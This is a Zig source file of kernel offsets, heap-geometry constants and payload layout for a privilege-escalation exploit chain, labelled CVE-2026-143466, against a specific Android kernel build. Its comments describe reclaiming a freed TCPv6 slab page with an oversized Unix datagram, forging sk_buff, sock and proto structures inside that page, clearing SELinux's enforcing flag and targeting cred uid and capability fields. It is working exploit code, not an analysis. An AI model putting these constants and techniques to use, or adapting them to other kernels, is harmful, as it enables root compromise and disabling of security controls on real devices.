//! Kernel-side constants and structure offsets for the CVE-2026-143466 chain
//! on 6.18.21-android17-5-gc3cd730ba182-abogki587179908-4k.
//!
//! Kernel image symbol addresses are generated from `kernel/syms.txt` into
//! `kernel_addrs.zig` (`tools/gen_kernel_addrs.py`); update that file via the
//! script after a kernel upgrade.  Offsets/geometry below still need a manual
//! review against the new kernel's BTF if the structures changed.
//!
//! Snapshot link base is 0xffffffc080000000; every kernel-image symbol used
//! at runtime must be `link_addr + slide`.  Direct-map (cred, np, B) pointers
//! come straight from kernel probes and need no slide.

const addrs = @import("kernel_addrs.zig");

// ---- link-time symbols (add slide) ---------------------------------------

/// `inet6_cleanup_sock` — kprobe here gives us `ip` (slide) and `np` (sk+0x358).
pub const LINK_INET6_CLEANUP_SOCK: u64 = addrs.INET6_CLEANUP_SOCK;
/// `sock_rfree` — kCFI-valid skb destructor (`typeid = 0x121b693e`).
pub const LINK_SOCK_RFREE: u64 = addrs.SOCK_RFREE;
/// `struct selinux_state` (BTF offset 0: `bool enforcing`); subtracting 1
/// from its low u32 clears the low byte (1 -> 0) without touching neighbors.
pub const LINK_SELINUX_STATE: u64 = addrs.SELINUX_STATE;
/// `__sk_mem_reduce_allocated` is reached through `sock_rfree`; the target
/// kernel's `sk_mem_pcpu_rsv` batching kicks in when the *new* 32-bit value
/// is <= -256.  Our write targets always end up at 0 or -1, so we stay clear.

// ---- slide constraints ----------------------------------------------------

pub const SLIDE_ALIGN: u64 = 0x200000;
pub const SLIDE_MAX: u64 = 0x4000000000;

// ---- heap geometry --------------------------------------------------------

/// `struct tcp6_sock` is 0xa00 bytes (BTF), but the SLUB cache `TCPv6` has
/// object size 0xa40 (2624, /proc/slabinfo) and 12 objects in an order-3
/// (32 KiB) slab.  Observed probe `np` values confirm the 0xa40 stride.
pub const TCP6_OBJECT_BYTES: u64 = 0xa40;
pub const PINET6_OFFSET: u64 = 0x980;
pub const OBJECTS_PER_SLAB: u64 = 12;
pub const SLAB_BYTES: u64 = 0x8000;
pub const PAGE_BASE_MASK: u64 = ~@as(u64, 0x7fff);

// ---- ipv6_pinfo offsets (BTF) --------------------------------------------

pub const PINFO_OPT: u64 = 0x18;
pub const PINFO_PKTOPTIONS: u64 = 0x50;
pub const PINFO_RXPMTU: u64 = 0x58;
/// Padding / unused field inside ipv6_pinfo (between cork@0x60 and
/// ipv6_mc_list@0x70).  `inet6_cleanup_sock` never reads it, so the detection
/// payload can park a marker here and the kprobe can fetch it.
pub const PINFO_MARK: u64 = 0x68;

// ---- DGRAM payload layout (48768 bytes = 16000 linear + 32 KiB frag) ------

/// 48768-byte UDS datagram: `unix_dgram_sendmsg` sees len > SKB_MAX_ALLOC
/// (16000) and splits data_len = PAGE_ALIGN(len - 16000) = 32768, linear
/// header = 16000.  `alloc_skb_with_frags(16000, 32768, order=3)` then takes:
///   * one order-2 page for the 16000-byte linear head (kmalloc_reserve ->
///     kmalloc_size_roundup(16384), shinfo at offset 16000), and
///   * one order-3 (32 KiB) page for the frag payload: the exact allocation
///     order of a freed TCPv6 slab.  Page offset O carries payload[16000 + O],
///     so the whole reclaimed slab page is attacker controlled.
pub const DGRAM_LEN: usize = 48768;
pub const DGRAM_LINEAR_LEN: usize = 16000;
pub const DGRAM_FRAG_LEN: usize = 0x8000;
/// Fake sk_buff offset inside the reclaimed 32 KiB slab page (below slot0's
/// ipv6_pinfo at 0x980).
pub const FAKE_SKB_OFF: usize = 0x100;
/// Fake `struct sock` offset.
pub const FAKE_SK_OFF: usize = 0x400;
/// Fake `struct proto` offset.
pub const FAKE_PROT_OFF: usize = 0x680;
/// Fake `atomic_long_t` used as `prot->memory_allocated`.
pub const FAKE_ATOMIC_OFF: usize = 0x7c0;

// ---- sk_buff offsets (BTF / disassembly) ---------------------------------

pub const SKB_SK: usize = 0x18;
pub const SKB_REFS: usize = 0x58; // _skb_refdst, must be 0
pub const SKB_DESTRUCTOR: usize = 0x60;
pub const SKB_NFCT: usize = 0x68; // _nfct, must be 0
pub const SKB_FCLONE: usize = 0x7e; // bitfield byte: fclone = bits 2..3
pub const SKB_ACTIVE_EXT: usize = 0x7f; // must be 0
pub const SKB_END: usize = 0xd4;
pub const SKB_HEAD: usize = 0xd8; // 0 -> skips skb_release_data
pub const SKB_TRUESIZE: usize = 0xe8;
pub const SKB_USERS: usize = 0xec;
pub const SKB_FCLONE_CNT: usize = 0x1f0; // fclone refcount slot
pub const SKB_FAKE_SIZE: usize = 0x1f8;

// ---- sock offsets (BTF) ---------------------------------------------------

pub const SK_PROT: usize = 0x28;
pub const SK_RMEM_ALLOC: usize = 0xc0; // atomic_t sk_rmem_alloc (harmless here)
pub const SK_MEMCG: usize = 0x128;
pub const SK_RESERVED_MEM: usize = 0x160;
pub const SK_FORWARD_ALLOC: usize = 0x164;

// ---- proto offsets (BTF) --------------------------------------------------

pub const PROT_MEMORY_ALLOCATED: usize = 0x100;
pub const PROT_PER_CPU_FW_ALLOC: usize = 0x108;
pub const PROT_MEMORY_PRESSURE: usize = 0x118;

// ---- cred offsets (BTF) ---------------------------------------------------

pub const CRED_UID: u64 = 0x08;
pub const CRED_GID: u64 = 0x0c;
pub const CRED_SUID: u64 = 0x10;
pub const CRED_SGID: u64 = 0x14;
pub const CRED_EUID: u64 = 0x18;
pub const CRED_EGID: u64 = 0x1c;
pub const CRED_FSUID: u64 = 0x20;
pub const CRED_FSGID: u64 = 0x24;
pub const CRED_SECUREBITS: u64 = 0x28;
pub const CRED_CAP_PERMITTED: u64 = 0x38; // 2 x u32
pub const CRED_CAP_EFFECTIVE: u64 = 0x40; // 2 x u32
pub const CRED_CAP_BSET: u64 = 0x48; // 2 x u32 (bounding set)

// ---- constants used by the exploit ---------------------------------------

/// Marker at every slot's ipv6_pinfo+0x68 so the u6 kprobe can tell a
/// reclaimed (DGRAM-owned) page from a live tcp6_sock.
pub const MARK_MAGIC: u64 = 0x4f3350453436366d; // "O3PE466m"
